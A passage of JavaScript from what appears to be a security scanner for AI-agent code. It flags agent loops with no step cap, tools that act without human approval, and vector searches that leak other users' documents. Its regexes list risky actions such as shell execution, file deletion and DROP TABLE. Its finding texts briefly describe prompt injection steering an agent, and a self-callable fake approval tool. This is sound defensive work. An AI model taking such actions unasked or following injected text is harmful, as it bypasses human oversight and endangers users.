const HUMAN_TURN_RE = /(?<![\w$.])input\s*\(\s*(?:[fr]?["']|\))|\.input\s*\(\s*[fr]?["']|\brl\.question\s*\(|\breadline\.question|\bPromptSession\b|\binquirer\b|\bprocess\.stdin\b|\b(?:Prompt|Confirm|IntPrompt)\.ask\s*\(|\b(?:click|typer)\.prompt\s*\(|\bquestionary\.\w+\s*\(/;

function scanAgentLoops(rel, text, python, sel, add) {
  if (!sel.has("ai-agent.unbounded-loop")) return;
  const found = [];
  const loopRe = python
    ? /^[ \t]*while\s+([^\n:]{1,160}):/gm
    : /\bwhile\s*\(\s*([^)]{0,160})\)\s*\{|\bfor\s*\(\s*;\s*;\s*\)\s*\{()|\bdo\s*\{()/g;
  for (const m of text.matchAll(loopRe)) {
    const cond = m[1] || "";
    const { body } = blockAt(text, m.index, python);
    if (!MODEL_CALL_RE.test(body) || !TOOL_FEEDBACK_RE.test(body + cond)) continue;
    if (LOOP_COND_BOUND_RE.test(cond) || BODY_BOUND_RE.test(body) || LOOP_BODY_CAP_RE.test(body)) continue;
    // A do { } while (cond) loop: the condition is after the body.
    if (!python && m[0].startsWith("do")) {
      const tail = /^\s*while\s*\(([^)]{0,160})\)/.exec(text.slice(blockAt(text, m.index, false).end + 1, blockAt(text, m.index, false).end + 200));
      if (tail && LOOP_COND_BOUND_RE.test(tail[1])) continue;
    }
    // A loop that waits for the person at the keyboard every turn is a chat REPL, not a runaway agent.
    if (HUMAN_TURN_RE.test(body)) continue;
    // A counter declared just above the loop and checked in its condition or body (not max_tokens).
    const before = text.slice(Math.max(0, m.index - 600), m.index);
    if (new RegExp(STEP_CAP + String.raw`\s*=\s*\d+`).test(before) && new RegExp(STEP_CAP).test(cond + body)) continue;
    found.push({ index: m.index, kind: python ? `while ${cond.trim()}` : m[0].startsWith("for") ? "for (;;)" : m[0].startsWith("do") ? "do { } while" : `while (${cond.trim()})` });
  }
  // A function that calls the model, runs tools and calls itself again.
  const fnRe = python
    ? /^[ \t]*(?:async\s+)?def\s+(\w+)\s*\(([^)]{0,300})\)[^\n]*:/gm
    : /\b(?:async\s+)?function\s*\*?\s*([A-Za-z_$][\w$]*)\s*\(([^)]{0,300})\)\s*(?::\s*[^{]{1,80})?\{|\b(?:const|let)\s+([A-Za-z_$][\w$]*)\s*=\s*async\s*\(([^)]{0,300})\)\s*(?::\s*[^=]{1,80})?=>\s*\{/g;
  for (const m of text.matchAll(fnRe)) {
    const name = m[1] || m[3];
    const params = m[2] ?? m[4] ?? "";
    const { body } = blockAt(text, m.index, python);
    if (!new RegExp(`(?<![\\w$.])(?:this\\.|self\\.)?${escapeRe(name)}\\s*\\(`).test(body)) continue;
    if (!MODEL_CALL_RE.test(body) || !TOOL_FEEDBACK_RE.test(body)) continue;
    if (/depth|step|iter|turn|round|level|attempt|count|remaining|max|limit|hops|budget/i.test(params) || BODY_BOUND_RE.test(body)) continue;
    found.push({ index: m.index, kind: `recursive ${name}()` });
  }
  if (isAiFile(text)) {
    const u = SDK_UNBOUND_RE.exec(text);
    if (u) found.push({ index: u.index, kind: u[0].replace(/\s+/g, " ") });
  }
  for (const f of found.slice(0, 3)) {
    add("ai-agent.unbounded-loop", f.index, {
      title: "Agent loop has no step limit or spend limit",
      severity: "high",
      value: `${f.kind}: calls the model and feeds tool results back, with no step counter or budget`,
      why: "Risk: the loop stops only when the model decides to stop. A confused model, a tool that keeps failing, or text crafted to keep it busy can make it call the model hundreds of times in one request: one user, one bill in the hundreds of dollars, and a request that never finishes. Nothing here caps steps or money per run.",
      fix: "Fix: count steps and stop at a fixed maximum (for example 10 to 25), and keep a per-run spend total from each response's token usage that stops the run past a budget; return a clear 'stopped at the limit' result. With an SDK, set the cap explicitly: maxSteps / stopWhen: stepCountIs(n) in the AI SDK, max_iterations in LangChain, max_turns in agent SDKs. Prove it: a test with a fake model that always asks for another tool call asserts the run ends after the maximum number of model calls and reports the limit; re-run Caelo and this finding is gone.",
    });
  }
}

// ---- Item 6: tools that act without a human's yes --------------------------------------------------
// Insert/create calls are not counted: an additive write the user just asked for is the normal case.
// Nor is a single-record update of ordinary fields (a title, a time, a note): an edit the user asked
// for can be edited back. Updates of money, access or identity fields, deletes, payments, outbound
// messages, shell and raw SQL are.
const ACTION_BODY_RE = new RegExp(
  [
    String.raw`\bsendMail\(|\bsendEmail\(|\bsend_email\(|\bsend_mail\(|\bemails\.send\(|\bresend\.\w+\.send\(|\bsgMail\.send|\btransporter\.sendMail|\bsmtplib\b|\bpostmark\b|\bmailgun\b|\bmessages\.create\(\s*\{[^}]{0,200}\bto\s*:|\bchat\.postMessage\(|\bsend_sms\(|\bsendSms\(|\btwilio\b`,
    String.raw`\bstripe\.\w+\.(?:create|update|del|cancel|capture|confirm)\(|\bstripe\.(?:Charge|PaymentIntent|Refund|Transfer|Payout)\.create|\brefunds\.create|\btransfers\.create|\bpayouts\.create|\bcharges\.create|\bpaymentIntents\.(?:create|confirm|capture)`,
    String.raw`(?<!hash|hmac|cipher|digest|classList|cache|Cache|map|Map|set|Set|params|searchParams|headers|Headers|url|history|router|nav)\.(?:delete|destroy|remove|deleteMany|deleteOne|updateMany|updateOne|update|drop|truncate|delete_one|delete_many|update_one|update_many|bulk_write)\s*\(`,
    String.raw`\b(?:DELETE\s+FROM|UPDATE\s+[\w."]+\s+SET|DROP\s+TABLE|TRUNCATE\s+TABLE|ALTER\s+TABLE)\b|\bsession\.delete\(`,
    String.raw`\bfs\.(?:unlink|rm|rmdir|rmSync|unlinkSync|rmdirSync|promises\.(?:unlink|rm))\b|\bos\.(?:remove|unlink|rmdir)\(|\bshutil\.rmtree\(|\.unlink\(\s*\)`,
    String.raw`\bchild_process\b|\bexecSync\(|\bsubprocess\.|\bos\.system\(|\bexeca\(`,
    String.raw`hooks\.slack\.com|discord(?:app)?\.com\/api\/webhooks|api\.telegram\.org\/bot|api\.(?:twitter|x)\.com|graph\.facebook\.com|api\.linkedin\.com|hooks\.zapier\.com|\bv2\/tweets\b|\bcreateTweet\(|\btweet\(`,
    String.raw`\.(?:query|execute|executescript)\(\s*(?:sql|query|statement|command|args\.\w+|input\.\w+|params\.\w+)\s*[,)]`,
  ].join("|"),
);
const READ_NAME_RE = /^(?:get|read|list|search|fetch|find|lookup|look_up|check|view|show|describe|count|summari[sz]e|draft|preview|validate|estimate|calculate|compose|suggest|generate|request|start|create_\w*link)/i;
const APPROVAL_RE =
  /needsApproval|needs_approval|requireApproval|requiresApproval|require_approval|requires_approval|requireConfirmation|requiresConfirmation|requires_confirmation|require_confirmation|human_?in_?the_?loop|humanInTheLoop|HumanInTheLoop|HumanApproval|\binterrupt\s*\(|interrupt_before|interruptBefore|interrupt_on|pendingAction|pending_action|awaitingConfirmation|awaiting_confirmation|confirmAction|confirm_action|askForConfirmation|ask_for_confirmation|userConfirm|user_confirm|\bconfirmed\b|\bapprov(?:e|al|ed)\b|\bconfirm\s*\(|Approval(?:Queue|Gate|Required|Request|Policy)|approval_(?:queue|gate|required|request|policy)|\bgate_?tool\b|\bgateTool\b|validateAndConfirm|validate_and_confirm/i;
const UNTRUSTED_RE =
  /\bfetch\(\s*(?:url|link|href|args\.url|input\.url|params\.url)\b|web_?search|webSearch|\bbrowse|scrape|crawl|firecrawl|tavily|serper|serpapi|exa\.search|duckduckgo|cheerio|puppeteer|playwright|jsdom|readability|r\.jina\.ai|gmail|\bimap\b|inbox|read_?emails?|readEmails?|getEmails?|list_?emails?|listMessages|similaritySearch|similarity_search|match_documents|retriever|vectorStore|vector_store|pinecone|chroma|qdrant|weaviate|pdf-parse|pdfjs|pypdf|PyPDF2|unstructured/i;
// OpenAI or Anthropic function-tool declarations: a name next to a parameter schema.
const SCHEMA_TOOL_RE = /["']?name["']?\s*:\s*["']([\w-]{2,64})["']\s*,?[\s\S]{0,400}?["']?(?:parameters|input_schema|inputSchema)["']?\s*:/g;

// A name alone is enough only for actions that reach other people, money, or the machine. A generic
// delete, remove or cancel (a memory, a cron entry, a draft) needs a real side effect in the handler.
const STRONG_ACTION_NAME_RE =
  /send_?(?:e?mails?|sms|texts?|invoices?|payments?|money|funds|dms?|tweets?|notifications?|slack|whatsapp|telegram)|transfer|\bpay\b|_pay\b|^pay_|charge|refund|purchase|\bbuy|place_?order|tweet|publish|post_to|execute_?(?:sql|query|command|code|shell)|run_?(?:sql|query|command|shell|code|script)|^shell$|^bash$|shell_?(?:exec|run|command)|terminal|exec_?(?:command|shell)|delete_?(?:account|user|customer|database|table|repo|repository|project|org|organization|workspace|all)s?(?![a-z_])|drop_?(?:table|database|db)|wipe|purge/i;
// Any word of the name that says it only looks (terminal_read, tweet_detail, focus_terminal).
// The words of a tool name: snake_case, kebab-case and camelCase split alike.
const nameWords = (n) => n.replace(/([a-z0-9])([A-Z])/g, "$1_$2").toLowerCase().split(/[_\-\s.]+/);
const READ_WORDS = new Set(["read", "get", "list", "search", "detail", "details", "info", "status", "history", "log", "logs", "output", "focus", "view", "show", "lookup", "fetch", "find", "preview", "draft"]);
const READ_WORD_RE = { test: (n) => nameWords(n).some((w) => READ_WORDS.has(w)) };
// delete_own_last_message, delete_user_memory, clear_scratchpad: the agent tidying its own state.
const SELF_WORDS = new Set(["own", "memory", "memories", "scratchpad"]);
const SELF_SCOPE_RE = { test: (n) => nameWords(n).some((w) => SELF_WORDS.has(w)) };
const isStrongActionName = (n) => STRONG_ACTION_NAME_RE.test(n) && !READ_NAME_RE.test(n) && !READ_WORD_RE.test(n);
// A "confirmation" that is itself a tool the model can call is no confirmation at all.
const CONFIRM_TOOL_NAME_RE = /^(?:confirm|approve)|_(?:confirm|confirmed|approve|approved)$/i;
// Tool schemas dispatched by name in this file: the file is an agent's tool layer even with no model call.
const DISPATCH_RE = /(?:==|===)\s*["'][\w-]{2,64}["']|\bcase\s+["'][\w-]{2,64}["']\s*:|\btools?_?(?:map|registry|handlers?|functions?)\s*\[|\bhandlers?\s*\[\s*(?:name|tool_?name|call\.function\.name|block\.name)/;

// A program the person runs on their own machine: reads the terminal or its command line.
const LOCAL_AGENT_RE = /(?<![\w$.])input\s*\(|\breadline\b|\brl\.question\b|\bprocess\.argv\b|\bsys\.argv\b|^[^\S\n]*(?:import argparse|import click|import typer|from argparse)\b|from ['"](?:commander|yargs|ink)['"]|\bif __name__\s*==\s*['"]__main__['"]/m;

const SENSITIVE_FIELD_RE = /\b(?:cost|costs|price|amount|balance|credits?|refund\w*|paid|payment\w*|role|roles|plan|tier|is_?admin|isAdmin|permissions?|password\w*|email|owner\w*)\b/i;
// A run-level approval hook: AI SDK streamText({ toolApproval }) decides per call, by tool name, which
// calls wait for the user. With one in the project, a tool file shows no approval of its own.
export const HELD_CANDIDATE_RULES = new Set(["ai-agent.unconfirmed-action"]);
export function centralToolApproval(text) {
  return /\b(?:streamText|generateText|streamObject|generateObject|ToolLoopAgent|Experimental_Agent)\b/.test(text) && /\b(?:experimental_)?toolApproval\s*(?:[,}]|:\s*(?!\s*(?:undefined|null|false)\b))/.test(text);
}
/**
 * Tool names a dispatcher in this file sends through a confirmation before running:
 * if (toolCall.name === 'write_to_terminal') { await validator.validateAndConfirm(...) }.
 */
export function confirmedToolNames(rel, text) {
  const names = new Set();
  if (!CODE_FILE_RE.test(rel) || NOT_SERVED_RE.test(rel) || !APPROVAL_RE.test(text)) return names;
  for (const m of text.matchAll(/(?:===|==)\s*['"]([A-Za-z_][\w-]{1,63})['"]/g)) {
    const after = text.slice(m.index, m.index + 400);
    const gate = APPROVAL_RE.exec(after);
    // The approval call follows the name check closely, before any other tool name is compared.
    if (gate && !/(?:===|==)\s*['"][A-Za-z_][\w-]{1,63}['"]/.test(after.slice(m[0].length, gate.index))) names.add(m[1]);
  }
  return names;
}
/** The first real side effect in a tool body, skipping Python set/dict/list edits and read-only SQL. */
function actionIn(body, python, name = "") {
  const re = new RegExp(ACTION_BODY_RE.source, "g");
  for (const m of body.matchAll(re)) {
    const w = m[0];
    // keywords.update(...), seen.remove(x): an in-memory collection, not a record.
    if (python && /^\.(?:update|remove)\s*\($/.test(w)) {
      const recv = /([A-Za-z_]\w*)\s*(?:\)\s*)?$/.exec(body.slice(Math.max(0, m.index - 80), m.index));
      if (!recv || !/db|session|table|collection|objects|query|cursor|repo|model|client|supabase|firestore|doc|record|row|bucket|store|index/i.test(recv[1])) continue;
    }
    // .update() of one record that touches no money, access or identity field.
    if (/^\.(?:update|updateOne|update_one)\s*\($/.test(w) && !SENSITIVE_FIELD_RE.test(body)) continue;
    // A query helper running a statement that only reads (SELECT with no write keyword in the body).
    if (/^\.(?:query|execute|executescript)\(/.test(w) && /\bSELECT\b/i.test(body) && !/\b(?:INSERT\s+INTO|UPDATE\s+[\w."]+\s+SET|DELETE\s+FROM|DROP|TRUNCATE|ALTER)\b/i.test(body)) continue;
    // A tool named for reading (list_, get_, search_) that runs a query and writes nothing.
    if (/^\.(?:query|execute|executescript)\(/.test(w) && READ_NAME_RE.test(name) && !/\b(?:INSERT|UPDATE|DELETE|DROP|TRUNCATE|ALTER)\b|\.(?:commit|add|add_all|delete|merge|flush)\s*\(|\b(?:insert|update|delete)\s*\(/i.test(body)) continue;
    return m;
  }
  return null;
}

function scanActionTools(rel, text, python, flow, sel, add) {
  if (!sel.has("ai-agent.unconfirmed-action")) return;
  // Course chapters and sample plugins are read and run by a learner, not deployed for users.
  if (COURSE_PATH_RE.test(rel)) return;
  // MCP hosts ask the user per call, unless the server ships its own fake approval tool.
  // MCP tool definitions kept in their own file (typed with the SDK's Tool type) belong to an MCP server too.
  // A JSON-schema inputSchema outside the AI SDK (whose tool() also says inputSchema) is the MCP tool shape.
  const mcp = /McpServer|@modelcontextprotocol\/sdk\/(?:server|types)|FastMCP|from mcp\b|mcp\.server/.test(text) || (/\binputSchema\s*:\s*\{/.test(text) && !/from\s+['"]ai['"]|require\(\s*['"]ai['"]\s*\)/.test(text));
  if (!isAiFile(text) && !(SCHEMA_TOOL_RE.test(text) && DISPATCH_RE.test(text)) && !mcp) return;
  SCHEMA_TOOL_RE.lastIndex = 0;
  const declared = [...text.matchAll(SCHEMA_TOOL_RE)].map((m) => ({ name: m[1], index: m.index }));
  const mcpTools = mcp ? mcpToolSpans(text, python) : [];
  const allNames = [...flow.tools.map((t) => t.name), ...declared.map((d) => d.name), ...mcpTools.map((t) => t.name)];
  const confirmTool = allNames.find((n) => CONFIRM_TOOL_NAME_RE.test(n));
  // With a confirm tool the model can call, approval words in the file prove nothing.
  const fake = confirmTool || null;
  const fileApproval = !fake && APPROVAL_RE.test(text);
  const untrusted = UNTRUSTED_RE.test(text);
  // A local agent the person at the keyboard runs for themselves: only text from elsewhere can steer it.
  const local = !mcp && !isServerFile(rel, text) && LOCAL_AGENT_RE.test(text);
  const tools = [];
  if (mcp) {
    if (!fake) return;
    // Report the confirm tool when it runs the staged action itself, else the action it confirms.
    for (const c of mcpTools.filter((t) => CONFIRM_TOOL_NAME_RE.test(t.name))) {
      const act = ACTION_BODY_RE.exec(c.body);
      const base = mcpTools.find((t) => t !== c && c.name.startsWith(t.name) && (ACTION_BODY_RE.test(t.body) || isStrongActionName(t.name)));
      if (act || base) tools.push({ name: c.name, index: c.index, how: act ? act[0].trim().slice(0, 60) : `confirms ${base.name}`, approval: false, fake: c.name });
    }
  }
  for (const t of flow.tools) {
    if (t.noHandler) continue; // no handler here: the app (often the user) completes the call
    if (SELF_SCOPE_RE.test(t.name)) continue;
    const act = actionIn(t.body, python, t.name);
    if (act || isStrongActionName(t.name)) tools.push({ name: t.name, index: t.index, how: act ? act[0].trim().slice(0, 60) : "its name", approval: !fake && APPROVAL_RE.test(t.body) });
  }
  const names = new Set(tools.map((t) => t.name));
  // A declaration with no handler in this file counts only when this file also dispatches calls by name.
  const dispatched = (n) => {
    const q = escapeRe(n);
    return new RegExp(String.raw`(?:==|===)\s*["']${q}["']|\bcase\s+["']${q}["']\s*:|["']${q}["']\s*:\s*(?:async\s+)?(?:\(|function\b|[A-Za-z_$][\w$.]*\s*[,}\n])|\bdef\s+${q}\s*\(|\b(?:async\s+)?function\s+${q}\s*\(`).test(text);
  };
  for (const d of declared) {
    if (names.has(d.name) || SELF_SCOPE_RE.test(d.name) || !isStrongActionName(d.name) || !dispatched(d.name)) continue;
    names.add(d.name);
    tools.push({ name: d.name, index: d.index, how: "its name", approval: false });
  }
  for (const t of tools) {
    if (t.approval || fileApproval) continue;
    if (local && !untrusted) continue;
    add("ai-agent.unconfirmed-action", t.index, {
      tool: t.name,
      title: `The model can run "${t.name}" with no human confirmation`,
      severity: untrusted ? "high" : "medium",
      value: `tool ${t.name} acts (${t.how}) with no approval step${fake ? `; the only confirmation is the ${t.fake || fake} tool, which the model can call itself` : ""}${untrusted ? "; untrusted text (web, email, documents or RAG) reaches the same agent" : ""}`,
      why: `Risk: the model decides on its own when to call ${t.name}, and it changes the world (sends, deletes, updates, pays or runs something) the moment it does. A misunderstanding, a hallucinated argument, or instructions hidden in text the model reads${untrusted ? " (this agent also reads web pages, emails, files or retrieved documents, so anyone who can put text there can steer it)" : ""} can make it act for the wrong person, on the wrong record, or for an attacker, with no one asked first.`,
      fix: `Fix: make ${t.name} propose, not act: return a pending action the user approves in the UI (AI SDK needsApproval: true or a tool without execute that the client confirms, LangGraph interrupt(), or a pending_actions row that a signed-in user confirms), and check on the server that the approver owns the resource. Keep tools that read untrusted text in a separate agent from tools that act. Prove it: a test where the model's output asks for ${t.name} shows the side effect does not happen (no email sent, no row changed, no charge) until a confirm request from the owner arrives; re-run Caelo and this finding is gone.`,
    });
  }
}

// ---- Item 8: vector search with no tenant or user filter ----------------------------------------
const OWNER_KEY = String.raw`(?:user_?id|userId|owner_?id|ownerId|tenant_?id|tenantId|org_?id|orgId|organization_?id|organizationId|workspace_?id|workspaceId|team_?id|teamId|account_?id|accountId|company_?id|companyId|customer_?id|customerId|agency_?id|agencyId|store_?id|storeId|shop_?id|shopId|household_?id|householdId|created_by|createdBy|uid)`;
const OWNER_KEY_RE = new RegExp(`\\b${OWNER_KEY}\\b`);
// Ids that scope a search to one room, chat, document set or project: not an owner, but not "everyone".
const SCOPE_KEY_RE = /\b(?:p_)?(?:room|chat|conversation|session|thread|context|collection|project|document_?set|doc_?set|kb|knowledge_?base|notebook|space|channel|document|doc|file|bot|agent|character|course|case|matter)_?(?:id|ids|Id|Ids|ID)\b/;
// Benchmarks and research baselines run one person's data through the index.
const BENCH_PATH_RE = /(?:^|\/)(?:baselines?|benchmarks?|bench|experiments?|evals?|evaluation|research)\//i;
const VECTOR_LIB_RE = /pinecone|chroma|qdrant|weaviate|vectorstore|vector_store|VectorStore|similaritySearch|similarity_search|embedding/i;
const PER_USER_WRITE_RE = new RegExp(String.raw`metadatas?["']?\s*[:=]\s*[\[{][^}\]]{0,300}?\b${OWNER_KEY}\b|\.namespace\(\s*(?:user|tenant|org|workspace|team|account|session\??\.user|ctx\.user|req\.user)\w*|namespace\s*[:=]\s*(?:f["'][^"']*\{)?(?:user|tenant|org|workspace|team|account)\w*`);

/** Per-file vector facts: queries with no filter, and writes that tag rows with an owner. */
export function vectorFacts(rel, text) {
  const facts = { perUser: false, unfiltered: [], rpcs: [] };
  if (NOT_SERVED_RE.test(rel) || SCRATCH_PATH_RE.test(rel) || BENCH_PATH_RE.test(rel) || !CODE_FILE_RE.test(rel) || !VECTOR_LIB_RE.test(text)) return facts;
  const python = /\.py$/i.test(rel);
  facts.perUser = PER_USER_WRITE_RE.test(text);
  const lineOf = lineCounter(text);
  // Rows with an embedding and an owner written together: .insert({ content, embedding, user_id }).
  for (const m of text.matchAll(/\.(?:insert|upsert)\(\s*\[?\s*\{/g)) {
    const obj = inside(text, text.indexOf("{", m.index), 3000);
    if (/\bembedding\b/.test(obj) && OWNER_KEY_RE.test(obj)) facts.perUser = true;
  }
  // Supabase RPCs to a match function: judged against the SQL definition, if the project has one.
  // A client that forwards the caller's own Authorization header runs the function as that user, so row
  // level security applies to it; with its SQL absent, nothing here shows it reads other users' rows.
  const asCaller = /\bglobal\s*:\s*\{\s*headers\s*:\s*\{\s*['"]?Authorization['"]?\s*:\s*(?:req|request|event|c\.req|ctx\.req)\w*\.headers?\b/i.test(text);
  for (const m of text.matchAll(/\.rpc\(\s*['"](match_\w+|\w*(?:similar|semantic|vector)\w*)['"]\s*(?:,|\))/g)) {
    const open = text.indexOf("(", m.index);
    const args = inside(text, open, 2000);
    if (OWNER_KEY_RE.test(args) || SCOPE_KEY_RE.test(args) || /\bfilter\b/.test(args)) continue;
    if (asCaller) continue;
    // An owner filter chained on the result (.eq('user_id', ...)) scopes the rows.
    const close = matchClose(text, open, 2000);
    if (close !== -1 && new RegExp(String.raw`^[\s\S]{0,600}?\.(?:eq|in|match)\(\s*['"]${OWNER_KEY}['"]`).test(text.slice(close, close + 700))) continue;
    facts.rpcs.push({ line: lineOf(m.index), fn: m[1].toLowerCase() });
  }
  const queryRe = python
    ? /\.(query|similarity_search(?:_with_score|_with_relevance_scores)?|max_marginal_relevance_search|as_retriever|search|query_points)\s*\(/g
    : /\.(query|similaritySearch(?:WithScore|VectorWithScore)?|maxMarginalRelevanceSearch|asRetriever|search|queryPoints)\s*\(/g;
  for (const m of text.matchAll(queryRe)) {
    const open = m.index + m[0].length - 1;
    const args = inside(text, open, 3000);
    const before = text.slice(Math.max(0, m.index - 300), m.index);
    const method = m[1];
    if (quotedOnLine(text, m.index)) continue;
    // Which store: only calls that look like vector queries.
    const vectorCall = /similarity|marginal|retriever|Retriever/i.test(method)
      || (/^query$/.test(method) && /\b(?:topK|top_k|vector|queryTexts|query_texts|queryEmbeddings|query_embeddings|nResults|n_results)\b/.test(args))
      || (/^(?:search|query_points|queryPoints)$/.test(method) && /\b(?:collection_name|query_vector|vector|limit)\b/.test(args) && /qdrant/i.test(text));
    if (!vectorCall) continue;
    if (/\b(?:filter|where|namespace|query_filter|must|filters)\b/.test(args) || /\.namespace\(|namespace\s*[:=]/.test(before) || OWNER_KEY_RE.test(args) || SCOPE_KEY_RE.test(args)) continue;
    // A retriever built once with search_kwargs or a filter is filtered.
    if (/as_?[Rr]etriever/.test(method) && /search_kwargs|searchKwargs|filter/.test(args)) continue;
    facts.unfiltered.push({ line: lineOf(m.index), call: `.${method}(`, store: (/pinecone/i.test(text) ? "Pinecone" : /chroma/i.test(text) ? "Chroma" : /qdrant/i.test(text) ? "Qdrant" : /weaviate/i.test(text) ? "Weaviate" : "vector store") });
  }
  // pgvector SQL in code: ORDER BY embedding <=> ... with no owner condition in the same statement.
  for (const m of text.matchAll(/ORDER\s+BY\s+[\w."]*\s*(?:<=>|<->|<#>)/gi)) {
    if (/\bfixCode\b|\bexample\b/i.test(text.slice(Math.max(0, m.index - 200), m.index))) continue;
    const before = text.slice(Math.max(0, m.index - 1500), m.index);
    const sel = before.toUpperCase().lastIndexOf("SELECT");
    const stmt = (sel === -1 ? before : before.slice(sel)) + text.slice(m.index, m.index + 200);
    if (OWNER_KEY_RE.test(stmt) || SCOPE_KEY_RE.test(stmt) || /auth\.uid\(\)/i.test(stmt)) continue;
    facts.unfiltered.push({ line: lineOf(m.index), call: "ORDER BY embedding <=>", store: "pgvector" });
  }
  return facts;
}

/**
 * SQL migrations: vector search functions that skip row ownership on per-user tables. Also returns
 * whether any table holds per-user embeddings, and which match functions are defined (and whether
 * each one is safe), so code that calls them by RPC can be judged.
 */
function sqlVectorFindings(sqlFiles) {
  const tables = new Map(); // name -> { owner: bool, rls: bool, vector: bool }
  const defined = new Map(); // function name -> safe (bool)
  let perUserTable = false;
  const all = sqlFiles.map((f) => f.text).join("\n");
  for (const m of all.matchAll(/create\s+table\s+(?:if\s+not\s+exists\s+)?([\w."]+)\s*\(/gi)) {
    const name = m[1].replace(/"/g, "").replace(/^public\./i, "").toLowerCase();
    const body = inside(all, all.indexOf("(", m.index), 20000);
    const t = { owner: OWNER_KEY_RE.test(body), rls: false, vector: /\bvector\s*\(|\bembedding\b/i.test(body) };
    tables.set(name, t);
    if (t.owner && t.vector) perUserTable = true;
  }
  for (const m of all.matchAll(/alter\s+table\s+(?:only\s+)?(?:if\s+exists\s+)?([\w."]+)\s+enable\s+row\s+level\s+security/gi)) {
    const t = tables.get(m[1].replace(/"/g, "").replace(/^public\./i, "").toLowerCase());
    if (t) t.rls = true;
  }
  const latest = new Map(); // function name -> hit or null, from the last migration that defines it
  // Migrations apply in file name order; a later CREATE OR REPLACE is the one that runs.
  for (const f of [...sqlFiles].sort((a, b) => (a.relPath < b.relPath ? -1 : a.relPath > b.relPath ? 1 : 0))) {
    const lineOf = lineCounter(f.text);
    for (const m of f.text.matchAll(/create\s+(?:or\s+replace\s+)?function\s+([\w."]+)\s*\(/gi)) {
      const rest = f.text.slice(m.index, m.index + 12000);
      const endM = /\$(\w*)\$[\s\S]*?\$\1\$|'[\s\S]*?'\s*;/.exec(rest);
      const def = endM ? rest.slice(0, endM.index + endM[0].length + 200) : rest.slice(0, 3000);
      if (!/<=>|<->|<#>/.test(def)) continue;
      const fnName = m[1].replace(/"/g, "").replace(/^\w+\./, "").toLowerCase();
      const from = /\bfrom\s+([\w."]+)/i.exec(def.slice(def.indexOf("$") === -1 ? 0 : def.indexOf("$")));
      const table = from && from[1].replace(/"/g, "").replace(/^public\./i, "").toLowerCase();
      const t = table && tables.get(table);
      const body = def.slice(def.indexOf("$") === -1 ? 0 : def.indexOf("$"));
      const definer = /security\s+definer/i.test(def);
      const filtered = OWNER_KEY_RE.test(body) || SCOPE_KEY_RE.test(body) || /auth\.uid\(\)|auth\.jwt\(\)/i.test(body);
      defined.set(fnName, filtered || !t || !t.owner || (!definer && t.rls));
      latest.set(fnName, null);
      if (!t || !t.owner) continue; // shared knowledge base, or table not defined here
      if (filtered) continue;
      if (!definer && t.rls) continue; // invoker rights: row level security still applies
      latest.set(fnName, { file: f.relPath, line: lineOf(m.index), fn: m[1].replace(/"/g, ""), table, definer, rls: t.rls });
    }
  }
  const out = [...latest.values()].filter(Boolean);
  return { hits: out, perUserTable, defined };
}

function ragFinding(file, line, value, store, extra) {
  return {
    file,
    line,
    ruleId: "ai-rag.no-tenant-filter",
    title: "Vector search returns every user's documents, not just the caller's",
    severity: "high",
    value,
    why: `Risk: documents are stored per user or per customer, but this ${store} search has no filter on the owner${extra ? ` (${extra})` : ""}. The nearest chunks win whoever owns them, so one customer's question pulls another customer's private documents into the prompt, and the model quotes them back.`,
    fix: "Fix: filter every vector query by the owner taken from the server session, never from the request: a where/filter on user_id or tenant_id (Pinecone filter or one namespace per tenant, Chroma where, Qdrant filter), or for Supabase a match function with security invoker and a row level security policy on the embeddings table using auth.uid(). Prove it: a test stores a document for user A with a unique phrase, searches for that phrase as user B and asserts no result comes back; for Supabase, the same RPC called with user B's token returns 0 rows.",
    confidence: "needs_review",
    candidate: true,
  };
}

// ==== Wave 2 =======================================================================================
// Items 7 (reliability), 9 (CORS), 10 (MCP servers) of the build plan, and privacy items C3 (no
// retention or deletion path) and C6 (analytics capturing prompts). Same contract as wave 1: text
// matching only, one file at a time (retention joins stores and deletes across files), every finding
// an outcome.

/** The expression that starts at `at`: up to the first top-level , ; ) } ] or line end. */
function exprAt(text, at) {
  const end = Math.min(text.length, at + 400);
  let depth = 0;
  for (let i = at; i < end; i++) {
    const c = text[i];
    if (c === '"' || c === "'" || c === "`") { i = skipString(text, i, end); continue; }
    if ("([{".includes(c)) depth++;
    else if (")]}".includes(c)) { if (depth === 0) return text.slice(at, i); depth--; }
    else if ((c === "," || c === ";" || c === "\n") && depth === 0) return text.slice(at, i);
  }
  return text.slice(at, end);
}

/** True when `index` is inside a try block (JS braces, or a Python try: at a lower indent). */
let pyStringsCache = { text: null, spans: null };
/** Triple-quoted string spans of a Python file (the last file asked for is cached). */
function pyStringSpans(text) {
  if (pyStringsCache.text !== text) pyStringsCache = { text, spans: dataSpans(text, true) };
  return pyStringsCache.spans;
}

function insideTry(text, index, python) {
  if (python) {
    const lineStart = text.lastIndexOf("\n", index - 1) + 1;
    let indent = /^[ \t]*/.exec(text.slice(lineStart, lineStart + 200))[0].length;
    let pos = lineStart - 1;
    // Lines of a triple-quoted string (a prompt template) say nothing about the code's nesting.
    const strings = pyStringSpans(text);
    for (let n = 0; pos > 0 && n < 600; n++) {
      const start = text.lastIndexOf("\n", pos - 1) + 1;
      const line = text.slice(start, pos);
      pos = start - 1;
      if (!line.trim() || /^\s*#/.test(line) || inSpans(strings, start)) continue;
      const ind = /^[ \t]*/.exec(line)[0].length;
      if (ind >= indent) continue;
      indent = ind;
      if (/^\s*try\s*:/.test(line)) return true;
      if (/^\s*(?:async\s+)?def\s|^\s*class\s/.test(line) || ind === 0) return false;
    }
    return false;
  }
  const re = /\btry\s*\{/g;
  re.lastIndex = Math.max(0, index - 12000);
  for (let m = re.exec(text); m && m.index < index; m = re.exec(text)) {
    const close = matchClose(text, text.indexOf("{", m.index), 40000);
    if (close === -1 || close > index) return true;
  }
  return false;
}

/** Names assigned (directly or through other names) from an expression that `seed` accepts. */
function derivedNames(body, seed, python) {
  const names = new Set();
  const assignRe = python
    ? /^[ \t]*([A-Za-z_]\w*)\s*(?::\s*[\w\[\], .|]+)?=(?!=)\s*([^\n]{1,300})/gm
    : /\b(?:const|let|var)\s+(?:([A-Za-z_$][\w$]*)|\{([^}]{1,200})\})\s*(?::\s*[^=;\n]{1,60})?=(?!=)\s*([^;\n]{1,300})/g;
  const assigns = [...body.matchAll(assignRe)].map((m) => ({
    names: python ? [m[1]] : m[1] ? [m[1]] : (m[2] || "").split(",").map((s) => s.split(":").pop().split("=")[0].trim()).filter((s) => /^[A-Za-z_$][\w$]*$/.test(s)),
    rhs: python ? m[2] : m[3],
  }));
  for (let round = 0; round < 3; round++) {
    for (const a of assigns) {
